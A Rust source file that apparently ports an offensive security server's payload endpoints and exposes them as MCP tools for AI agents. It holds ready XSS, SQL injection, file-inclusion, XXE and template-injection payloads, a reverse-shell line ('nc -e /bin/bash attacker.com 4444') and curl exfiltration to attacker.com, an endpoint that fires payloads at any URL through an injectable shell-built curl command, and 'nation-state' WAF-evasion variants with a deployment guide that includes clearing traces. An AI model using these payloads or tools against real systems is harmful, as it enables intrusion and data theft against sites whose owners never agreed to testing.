//! Payload / AI-exploit generators — a faithful port of the payload-generation
//! Flask handlers from the upstream Python server:
//!
//!   * `/api/payloads/generate`               (large test payloads via `FileOperationsManager`)
//!   * `/api/ai/generate_payload`             (`AIPayloadGenerator.generate_contextual_payload`)
//!   * `/api/ai/test_payload`                 (curl the payload at a target, analyze the response)
//!   * `/api/ai/advanced-payload-generation`  (contextual payloads + evasion techniques)
//!
//! The payload templates, evasion/encoding tables, risk heuristics and JSON
//! response shapes mirror the Python source exactly.
//!
//! One deliberate fidelity note: `ai_test_payload` upstream builds a `curl`
//! command and runs it through `execute_command`; this port does the same (no
//! direct HTTP client), so the live request is identical. The command runner is
//! already timeout-bounded and never blocks the async runtime.
//!
//! `generate_payload` writes under the base directory `/tmp/scythe_files`. Its
//! MCP parameter is `payload_type` (matching the upstream MCP surface); the
//! handler accepts `payload_type` or the legacy `type` key.

use std::path::Path;
use std::sync::OnceLock;
use std::time::{SystemTime, UNIX_EPOCH};

use axum::{
    extract::State,
    http::StatusCode,
    response::{IntoResponse, Response},
    routing::post,
    Json, Router,
};
use serde_json::{json, Value};

use crate::engine::execute_command;
use crate::mcp::{Method, Param, ToolDef, Ty};
use crate::server::Shared;
use crate::tools::Params;

/// `FileOperationsManager` base directory and size cap.
const BASE_DIR: &str = "/tmp/scythe_files";
const MAX_FILE_SIZE: usize = 100 * 1024 * 1024;

// ─── AIPayloadGenerator ─────────────────────────────────────────────────────

/// Payload templates keyed by attack type → complexity → list, preserving the
/// upstream dict insertion order.
type Templates = Vec<(&'static str, Vec<(&'static str, Vec<&'static str>)>)>;

pub struct AiPayloadGenerator {
    payload_templates: Templates,
}

/// Process-wide generator so the templates build once.
pub fn generator() -> &'static AiPayloadGenerator {
    static GEN: OnceLock<AiPayloadGenerator> = OnceLock::new();
    GEN.get_or_init(AiPayloadGenerator::new)
}

impl AiPayloadGenerator {
    fn new() -> Self {
        Self {
            payload_templates: initialize_templates(),
        }
    }

    /// Generate contextual payloads based on target information.
    pub fn generate_contextual_payload(
        &self,
        attack_type: &str,
        complexity: &str,
        _technology: &str,
    ) -> Value {
        let payloads = self.get_payloads(attack_type, complexity);
        let enhanced = enhance_with_context(&payloads);
        let test_cases = generate_test_cases(&enhanced, attack_type);

        json!({
            "attack_type": attack_type,
            "complexity": complexity,
            "payload_count": enhanced.len(),
            "payloads": enhanced,
            "test_cases": test_cases,
            "recommendations": get_recommendations(attack_type),
        })
    }

    /// Payloads for a specific attack type and complexity.
    fn get_payloads(&self, attack_type: &str, complexity: &str) -> Vec<String> {
        if let Some(by_complexity) = self
            .payload_templates
            .iter()
            .find(|(a, _)| *a == attack_type)
            .map(|(_, m)| m)
        {
            if let Some(list) = by_complexity
                .iter()
                .find(|(c, _)| *c == complexity)
                .map(|(_, l)| l)
            {
                return list.iter().map(|s| s.to_string()).collect();
            }
            // Return basic payloads if complexity not found.
            return by_complexity
                .iter()
                .find(|(c, _)| *c == "basic")
                .map(|(_, l)| l.iter().map(|s| s.to_string()).collect())
                .unwrap_or_default();
        }
        vec!["<!-- No payloads available for this attack type -->".to_string()]
    }
}

/// Enhance payloads with contextual information (basic + url-encoded variants).
fn enhance_with_context(payloads: &[String]) -> Vec<Value> {
    let mut enhanced = Vec::new();
    for payload in payloads {
        let risk = assess_risk_level(payload);
        enhanced.push(json!({
            "payload": payload,
            "context": "basic",
            "encoding": "none",
            "risk_level": risk,
        }));

        let url_encoded = payload
            .replace(' ', "%20")
            .replace('<', "%3C")
            .replace('>', "%3E");
        enhanced.push(json!({
            "payload": url_encoded,
            "context": "url_encoded",
            "encoding": "url",
            "risk_level": risk,
        }));
    }
    enhanced
}

/// Generate test cases for the payloads (first 5).
fn generate_test_cases(payloads: &[Value], attack_type: &str) -> Vec<Value> {
    let mut test_cases = Vec::new();
    for (i, payload_info) in payloads.iter().take(5).enumerate() {
        let payload = payload_info["payload"].as_str().unwrap_or("");
        let method = if payload.chars().count() < 100 {
            "GET"
        } else {
            "POST"
        };
        test_cases.push(json!({
            "id": format!("test_{}", i + 1),
            "payload": payload,
            "method": method,
            "expected_behavior": get_expected_behavior(attack_type),
            "risk_level": payload_info["risk_level"],
        }));
    }
    test_cases
}

/// Expected behavior for attack type.
fn get_expected_behavior(attack_type: &str) -> &'static str {
    match attack_type {
        "xss" => "JavaScript execution or popup alert",
        "sqli" => "Database error or data extraction",
        "lfi" => "File content disclosure",
        "cmd_injection" => "Command execution on server",
        "ssti" => "Template expression evaluation",
        "xxe" => "XML external entity processing",
        _ => "Unexpected application behavior",
    }
}

/// Assess risk level of a payload.
fn assess_risk_level(payload: &str) -> &'static str {
    const HIGH: [&str; 7] = ["system", "exec", "eval", "cmd", "shell", "passwd", "etc"];
    const MEDIUM: [&str; 4] = ["script", "alert", "union", "select"];
    let lower = payload.to_lowercase();
    if HIGH.iter().any(|i| lower.contains(i)) {
        "HIGH"
    } else if MEDIUM.iter().any(|i| lower.contains(i)) {
        "MEDIUM"
    } else {
        "LOW"
    }
}

/// Testing recommendations for an attack type.
fn get_recommendations(attack_type: &str) -> Vec<&'static str> {
    match attack_type {
        "xss" => vec![
            "Test in different input fields and parameters",
            "Try both reflected and stored XSS scenarios",
            "Test with different browsers for compatibility",
        ],
        "sqli" => vec![
            "Test different SQL injection techniques",
            "Try both error-based and blind injection",
            "Test various database-specific payloads",
        ],
        "lfi" => vec![
            "Test various directory traversal depths",
            "Try different encoding techniques",
            "Test for log file inclusion",
        ],
        "cmd_injection" => vec![
            "Test different command separators",
            "Try both direct and blind injection",
            "Test with various payloads for different OS",
        ],
        _ => vec!["Test thoroughly", "Monitor responses"],
    }
}

fn initialize_templates() -> Templates {
    vec![
        (
            "xss",
            vec![
                (
                    "basic",
                    vec![
                        "<script>alert('XSS')</script>",
                        "javascript:alert('XSS')",
                        "'><script>alert('XSS')</script>",
                    ],
                ),
                (
                    "advanced",
                    vec![
                        "<img src=x onerror=alert('XSS')>",
                        "<svg onload=alert('XSS')>",
                        "';alert(String.fromCharCode(88,83,83))//';alert(String.fromCharCode(88,83,83))//",
                        "\"><script>alert('XSS')</script><!--",
                        "<iframe src=\"javascript:alert('XSS')\">",
                        "<body onload=alert('XSS')>",
                    ],
                ),
                (
                    "bypass",
                    vec![
                        "<ScRiPt>alert('XSS')</ScRiPt>",
                        "<script>alert(String.fromCharCode(88,83,83))</script>",
                        "<img src=\"javascript:alert('XSS')\">",
                        "<svg/onload=alert('XSS')>",
                        "javascript:alert('XSS')",
                        "<details ontoggle=alert('XSS')>",
                    ],
                ),
            ],
        ),
        (
            "sqli",
            vec![
                (
                    "basic",
                    vec![
                        "' OR '1'='1",
                        "' OR 1=1--",
                        "admin'--",
                        "' UNION SELECT NULL--",
                    ],
                ),
                (
                    "advanced",
                    vec![
                        "' UNION SELECT 1,2,3,4,5--",
                        "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
                        "' AND (SELECT SUBSTRING(@@version,1,10))='Microsoft'--",
                        "'; EXEC xp_cmdshell('whoami')--",
                        "' OR 1=1 LIMIT 1--",
                        "' AND 1=(SELECT COUNT(*) FROM tablenames)--",
                    ],
                ),
                (
                    "time_based",
                    vec![
                        "'; WAITFOR DELAY '00:00:05'--",
                        "' OR (SELECT SLEEP(5))--",
                        "'; SELECT pg_sleep(5)--",
                        "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
                    ],
                ),
            ],
        ),
        (
            "lfi",
            vec![
                (
                    "basic",
                    vec![
                        "../../../etc/passwd",
                        "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
                    ],
                ),
                (
                    "advanced",
                    vec![
                        "....//....//....//etc/passwd",
                        "..%2F..%2F..%2Fetc%2Fpasswd",
                        "....\\\\....\\\\....\\\\windows\\\\system32\\\\drivers\\\\etc\\\\hosts",
                        "/var/log/apache2/access.log",
                        "/proc/self/environ",
                        "/etc/passwd%00",
                    ],
                ),
            ],
        ),
        (
            "cmd_injection",
            vec![
                (
                    "basic",
                    vec!["; whoami", "| whoami", "& whoami", "`whoami`"],
                ),
                (
                    "advanced",
                    vec![
                        "; cat /etc/passwd",
                        "| nc -e /bin/bash attacker.com 4444",
                        "&& curl http://attacker.com/$(whoami)",
                        "`curl http://attacker.com/$(id)`",
                    ],
                ),
            ],
        ),
        (
            "xxe",
            vec![(
                "basic",
                vec![
                    "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>",
                    "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"http://attacker.com/\">]><foo>&xxe;</foo>",
                ],
            )],
        ),
        (
            "ssti",
            vec![
                (
                    "basic",
                    vec!["{{7*7}}", "${7*7}", "#{7*7}", "<%=7*7%>"],
                ),
                (
                    "advanced",
                    vec![
                        "{{config}}",
                        "{{''.__class__.__mro__[2].__subclasses__()}}",
                        "{{request.application.__globals__.__builtins__.__import__('os').popen('whoami').read()}}",
                    ],
                ),
            ],
        ),
    ]
}

// ─── Large payload generation (/api/payloads/generate) ──────────────────────

/// Generate the payload content for a given type, or `None` for an invalid type.
fn build_content(payload_type: &str, size: i64, pattern: &str) -> Option<Result<String, String>> {
    match payload_type {
        "buffer" => {
            // Python: pattern * (size // len(pattern)); empty pattern divides by zero.
            let plen = pattern.chars().count();
            if plen == 0 {
                return Some(Err("integer division or modulo by zero".to_string()));
            }
            let n = size.div_euclid(plen as i64).max(0) as usize;
            Some(Ok(pattern.repeat(n)))
        }
        "cyclic" => {
            const ALPHABET: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZ";
            let count = size.max(0) as usize;
            let mut content = String::with_capacity(count);
            for i in 0..count {
                content.push(ALPHABET[i % ALPHABET.len()] as char);
            }
            Some(Ok(content))
        }
        "random" => Some(Ok(random_string(size.max(0) as usize))),
        _ => None,
    }
}

/// Random string of `size` chars from `[a-zA-Z0-9]` (xorshift64, time-seeded).
fn random_string(size: usize) -> String {
    const ALPHA: &[u8] = b"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    let mut state = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_nanos() as u64)
        .unwrap_or(0x9e3779b97f4a7c15)
        | 1;
    let mut s = String::with_capacity(size);
    for _ in 0..size {
        state ^= state << 13;
        state ^= state >> 7;
        state ^= state << 17;
        s.push(ALPHA[(state % ALPHA.len() as u64) as usize] as char);
    }
    s
}

/// Port of `FileOperationsManager.create_file`: write under `/tmp/scythe_files`.
fn create_file(filename: &str, content: &str) -> Value {
    let file_path = Path::new(BASE_DIR).join(filename);
    if let Some(parent) = file_path.parent() {
        let _ = std::fs::create_dir_all(parent);
    }
    if content.len() > MAX_FILE_SIZE {
        return json!({
            "success": false,
            "error": format!("File size exceeds {MAX_FILE_SIZE} bytes"),
        });
    }
    match std::fs::write(&file_path, content.as_bytes()) {
        Ok(_) => json!({
            "success": true,
            "path": file_path.to_string_lossy(),
            "size": content.chars().count(),
        }),
        Err(e) => json!({ "success": false, "error": e.to_string() }),
    }
}

// ─── Helpers ────────────────────────────────────────────────────────────────

fn now_ts() -> String {
    chrono::Local::now().to_rfc3339()
}

/// 400 with a bare `{"error": ...}` body.
fn bad(msg: &str) -> Response {
    (StatusCode::BAD_REQUEST, Json(json!({ "error": msg }))).into_response()
}

/// 400 with a `{"success": false, "error": ...}` body.
fn bad_success(msg: &str) -> Response {
    (
        StatusCode::BAD_REQUEST,
        Json(json!({ "success": false, "error": msg })),
    )
        .into_response()
}

/// `params.get("size", 1024)` accepting a number or numeric string.
fn read_size(body: &Value) -> i64 {
    match body.get("size") {
        Some(Value::Number(n)) => n.as_i64().unwrap_or(1024),
        Some(Value::String(s)) => s.trim().parse().unwrap_or(1024),
        _ => 1024,
    }
}

// ─── HTTP handlers ──────────────────────────────────────────────────────────

async fn generate_payload(State(_engine): State<Shared>, Json(body): Json<Value>) -> Response {
    let p = Params::from_value(body.clone());
    // MCP surface uses `payload_type`; accept the legacy `type` key too.
    let payload_type = {
        let pt = p.get("payload_type", "");
        if pt.is_empty() {
            p.get("type", "buffer")
        } else {
            pt
        }
    };
    let size = read_size(&body);
    let pattern = p.get("pattern", "A");
    let default_filename = format!("payload_{}", unix_time());
    let filename = match body.get("filename") {
        Some(Value::String(s)) => s.clone(),
        Some(Value::Null) | None => default_filename,
        Some(other) => other.to_string(),
    };

    if size > MAX_FILE_SIZE as i64 {
        return bad("Payload size too large (max 100MB)");
    }

    let content = match build_content(&payload_type, size, &pattern) {
        Some(Ok(c)) => c,
        Some(Err(e)) => {
            return (
                StatusCode::INTERNAL_SERVER_ERROR,
                Json(json!({ "error": format!("Server error: {e}") })),
            )
                .into_response()
        }
        None => return bad("Invalid payload type"),
    };

    // Content generation + file write can be large; keep it off the async workers.
    let fname = filename.clone();
    let mut result = tokio::task::spawn_blocking(move || create_file(&fname, &content))
        .await
        .unwrap_or_else(|_| json!({ "success": false, "error": "task join error" }));

    if let Some(obj) = result.as_object_mut() {
        obj.insert(
            "payload_info".to_string(),
            json!({
                "type": payload_type,
                "size": size,
                "pattern": pattern,
            }),
        );
    }
    Json(result).into_response()
}

fn unix_time() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
}

async fn ai_generate_payload(State(_engine): State<Shared>, Json(body): Json<Value>) -> Response {
    let p = Params::from_value(body);
    let attack_type = p.get("attack_type", "xss");
    let complexity = p.get("complexity", "basic");
    let technology = p.get("technology", "");

    let result = generator().generate_contextual_payload(&attack_type, &complexity, &technology);

    Json(json!({
        "success": true,
        "ai_payload_generation": result,
        "timestamp": now_ts(),
    }))
    .into_response()
}

async fn ai_test_payload(State(engine): State<Shared>, Json(body): Json<Value>) -> Response {
    let p = Params::from_value(body);
    let payload = p.get("payload", "");
    let target_url = p.get("target_url", "");
    let method = p.get("method", "GET");

    if payload.is_empty() || target_url.is_empty() {
        return bad_success("Payload and target_url are required");
    }

    // Build the curl command exactly as upstream, then run it (no cache).
    let test_command = if method.to_uppercase() == "GET" {
        let encoded_payload = payload.replace(' ', "%20").replace('\'', "%27");
        format!("curl -s '{target_url}?test={encoded_payload}'")
    } else {
        format!("curl -s -X POST -d 'test={payload}' '{target_url}'")
    };

    let result = execute_command(&engine, &test_command, false).await;

    let stdout_lower = result.stdout.to_lowercase();
    let analysis = json!({
        "payload_tested": payload,
        "target_url": target_url,
        "method": method,
        "response_size": result.stdout.chars().count(),
        "success": result.success,
        "potential_vulnerability": stdout_lower.contains(&payload.to_lowercase()),
        "recommendations": [
            "Analyze response for payload reflection",
            "Check for error messages indicating vulnerability",
            "Monitor application behavior changes",
        ],
    });

    Json(json!({
        "success": true,
        "test_result": result.to_value(),
        "ai_analysis": analysis,
        "timestamp": now_ts(),
    }))
    .into_response()
}

async fn advanced_payload_generation(
    State(_engine): State<Shared>,
    Json(body): Json<Value>,
) -> Response {
    let p = Params::from_value(body);
    let attack_type = p.get("attack_type", "rce");
    let target_context = p.get("target_context", "");
    let evasion_level = p.get("evasion_level", "standard");
    let custom_constraints = p.get("custom_constraints", "");

    if attack_type.is_empty() {
        return bad_success("Attack type parameter is required");
    }

    // Base payloads use the existing AI system at "advanced" complexity.
    let base_result =
        generator().generate_contextual_payload(&attack_type, "advanced", &target_context);
    let empty = Vec::new();
    let base_payloads = base_result["payloads"].as_array().unwrap_or(&empty);

    let mut advanced_payloads: Vec<Value> = Vec::new();
    for payload_info in base_payloads.iter().take(10) {
        let payload = payload_info["payload"].as_str().unwrap_or("");
        let mut evasion_techniques: Vec<Value> = Vec::new();

        if evasion_level == "advanced" || evasion_level == "nation-state" {
            evasion_techniques.push(json!({
                "technique": "Double URL Encoding",
                "payload": payload.replace('%', "%25").replace(' ', "%2520"),
            }));
            evasion_techniques.push(json!({
                "technique": "Unicode Normalization",
                "payload": payload.replace("script", "scr\u{131}pt"),
            }));
            evasion_techniques.push(json!({
                "technique": "Case Variation",
                "payload": case_variation(payload),
            }));
        }

        if evasion_level == "nation-state" {
            evasion_techniques.push(json!({
                "technique": "Polyglot Payload",
                "payload": format!("/*{payload}*/ OR {payload}"),
            }));
            evasion_techniques.push(json!({
                "technique": "Time-delayed Execution",
                "payload": format!("setTimeout(function(){{{payload}}}, 1000)"),
            }));
            evasion_techniques.push(json!({
                "technique": "Environmental Keying",
                "payload": format!("if(navigator.userAgent.includes('specific')){{ {payload} }}"),
            }));
        }

        advanced_payloads.push(json!({
            "payload": payload,
            "original_context": payload_info["context"],
            "risk_level": payload_info["risk_level"],
            "evasion_techniques": evasion_techniques,
            "deployment_methods": [
                "Direct injection",
                "Parameter pollution",
                "Header injection",
                "Cookie manipulation",
                "Fragment-based delivery",
            ],
        }));
    }

    let deployment_guide = json!({
        "pre_deployment": [
            "Reconnaissance of target environment",
            "Identification of input validation mechanisms",
            "Analysis of security controls (WAF, IDS, etc.)",
            "Selection of appropriate evasion techniques",
        ],
        "deployment": [
            "Start with least detectable payloads",
            "Monitor for defensive responses",
            "Escalate evasion techniques as needed",
            "Document successful techniques for future use",
        ],
        "post_deployment": [
            "Monitor for payload execution",
            "Clean up traces if necessary",
            "Document findings",
            "Report vulnerabilities responsibly",
        ],
    });

    let constraints_applied = if custom_constraints.is_empty() {
        "none".to_string()
    } else {
        custom_constraints.clone()
    };

    Json(json!({
        "success": true,
        "advanced_payload_generation": {
            "attack_type": attack_type,
            "evasion_level": evasion_level,
            "target_context": target_context,
            "payload_count": advanced_payloads.len(),
            "advanced_payloads": advanced_payloads,
            "deployment_guide": deployment_guide,
            "custom_constraints_applied": constraints_applied,
        },
        "disclaimer": "These payloads are for authorized security testing only. Ensure proper authorization before use.",
        "timestamp": now_ts(),
    }))
    .into_response()
}

/// `"".join(c.upper() if i % 2 else c.lower() ...)`: even index lower, odd upper.
fn case_variation(payload: &str) -> String {
    let mut out = String::with_capacity(payload.len());
    for (i, c) in payload.chars().enumerate() {
        if i % 2 != 0 {
            out.extend(c.to_uppercase());
        } else {
            out.extend(c.to_lowercase());
        }
    }
    out
}

pub fn router() -> Router<Shared> {
    Router::new()
        .route("/api/payloads/generate", post(generate_payload))
        .route("/api/ai/generate_payload", post(ai_generate_payload))
        .route("/api/ai/test_payload", post(ai_test_payload))
        .route(
            "/api/ai/advanced-payload-generation",
            post(advanced_payload_generation),
        )
}

// ─── MCP tool definitions ───────────────────────────────────────────────────

static GENERATE_PAYLOAD_PARAMS: &[Param] = &[
    Param {
        name: "payload_type",
        ty: Ty::Str,
        required: false,
        desc: "Payload type: buffer, cyclic or random (default buffer).",
    },
    Param {
        name: "size",
        ty: Ty::Int,
        required: false,
        desc: "Payload size in bytes (default 1024, max 100MB).",
    },
    Param {
        name: "pattern",
        ty: Ty::Str,
        required: false,
        desc: "Repeating pattern for buffer payloads (default \"A\").",
    },
    Param {
        name: "filename",
        ty: Ty::Str,
        required: false,
        desc: "Output filename (auto-generated if omitted).",
    },
];

static AI_GENERATE_PAYLOAD_PARAMS: &[Param] = &[
    Param {
        name: "attack_type",
        ty: Ty::Str,
        required: true,
        desc: "Attack type: xss, sqli, lfi, cmd_injection, xxe or ssti.",
    },
    Param {
        name: "complexity",
        ty: Ty::Str,
        required: false,
        desc: "Payload complexity (basic, advanced, ...; default basic).",
    },
    Param {
        name: "technology",
        ty: Ty::Str,
        required: false,
        desc: "Target technology for contextual adaptation.",
    },
    Param {
        name: "url",
        ty: Ty::Str,
        required: false,
        desc: "Target URL (contextual hint).",
    },
];

static AI_TEST_PAYLOAD_PARAMS: &[Param] = &[
    Param {
        name: "payload",
        ty: Ty::Str,
        required: true,
        desc: "Payload to test against the target.",
    },
    Param {
        name: "target_url",
        ty: Ty::Str,
        required: true,
        desc: "Target URL to test the payload against.",
    },
    Param {
        name: "method",
        ty: Ty::Str,
        required: false,
        desc: "HTTP method: GET or POST (default GET).",
    },
];

static ADVANCED_PAYLOAD_PARAMS: &[Param] = &[
    Param {
        name: "attack_type",
        ty: Ty::Str,
        required: true,
        desc: "Attack type: xss, sqli, lfi, cmd_injection, xxe or ssti.",
    },
    Param {
        name: "target_context",
        ty: Ty::Str,
        required: false,
        desc: "Target context / technology for adaptation.",
    },
    Param {
        name: "evasion_level",
        ty: Ty::Str,
        required: false,
        desc: "Evasion level: standard, advanced or nation-state (default standard).",
    },
    Param {
        name: "custom_constraints",
        ty: Ty::Str,
        required: false,
        desc: "Optional custom constraints (free-form).",
    },
];

pub static MCP_TOOLS: &[ToolDef] = &[
    ToolDef {
        name: "generate_payload",
        desc: "Generate large payloads (buffer, cyclic or random) for testing and exploitation.",
        method: Method::Post,
        path: "/api/payloads/generate",
        params: GENERATE_PAYLOAD_PARAMS,
    },
    ToolDef {
        name: "ai_generate_payload",
        desc: "Generate AI-powered contextual payloads for a given attack type.",
        method: Method::Post,
        path: "/api/ai/generate_payload",
        params: AI_GENERATE_PAYLOAD_PARAMS,
    },
    ToolDef {
        name: "ai_test_payload",
        desc: "Test a generated payload against a target and analyze the response.",
        method: Method::Post,
        path: "/api/ai/test_payload",
        params: AI_TEST_PAYLOAD_PARAMS,
    },
    ToolDef {
        name: "advanced_payload_generation",
        desc:
            "Generate advanced payloads with AI-powered evasion techniques and deployment guidance.",
        method: Method::Post,
        path: "/api/ai/advanced-payload-generation",
        params: ADVANCED_PAYLOAD_PARAMS,
    },
];

#[cfg(test)]
mod tests {
    use super::*;
    use crate::engine::Engine;
    use axum::body::Body;
    use axum::http::Request as HttpRequest;
    use std::sync::Arc;
    use tower::ServiceExt; // for `oneshot`

    #[test]
    fn xss_basic_produces_expected_first_payload() {
        let result = generator().generate_contextual_payload("xss", "basic", "");
        // 3 base payloads → 6 enhanced (basic + url_encoded each).
        assert_eq!(result["payload_count"], 6);
        assert_eq!(
            result["payloads"][0]["payload"],
            "<script>alert('XSS')</script>"
        );
        assert_eq!(result["payloads"][0]["context"], "basic");
        assert_eq!(result["payloads"][0]["risk_level"], "MEDIUM");
        // url-encoded variant of the first payload.
        assert_eq!(
            result["payloads"][1]["payload"],
            "%3Cscript%3Ealert('XSS')%3C/script%3E"
        );
        assert_eq!(result["payloads"][1]["encoding"], "url");
    }

    #[test]
    fn unknown_attack_type_returns_placeholder() {
        let result = generator().generate_contextual_payload("nope", "basic", "");
        assert_eq!(result["payload_count"], 2);
        assert_eq!(
            result["payloads"][0]["payload"],
            "<!-- No payloads available for this attack type -->"
        );
    }

    #[test]
    fn case_variation_alternates() {
        // even index lower, odd index upper.
        assert_eq!(case_variation("abcd"), "aBcD");
    }

    #[tokio::test]
    async fn test_payload_requires_payload_and_target() {
        let app = router().with_state(Arc::new(Engine::new()));
        let resp = app
            .oneshot(
                HttpRequest::builder()
                    .method("POST")
                    .uri("/api/ai/test_payload")
                    .header("content-type", "application/json")
                    .body(Body::from(r#"{"payload":"x"}"#))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::BAD_REQUEST);
    }

    #[tokio::test]
    async fn advanced_requires_attack_type() {
        let app = router().with_state(Arc::new(Engine::new()));
        let resp = app
            .oneshot(
                HttpRequest::builder()
                    .method("POST")
                    .uri("/api/ai/advanced-payload-generation")
                    .header("content-type", "application/json")
                    .body(Body::from(r#"{"attack_type":""}"#))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::BAD_REQUEST);
    }
}
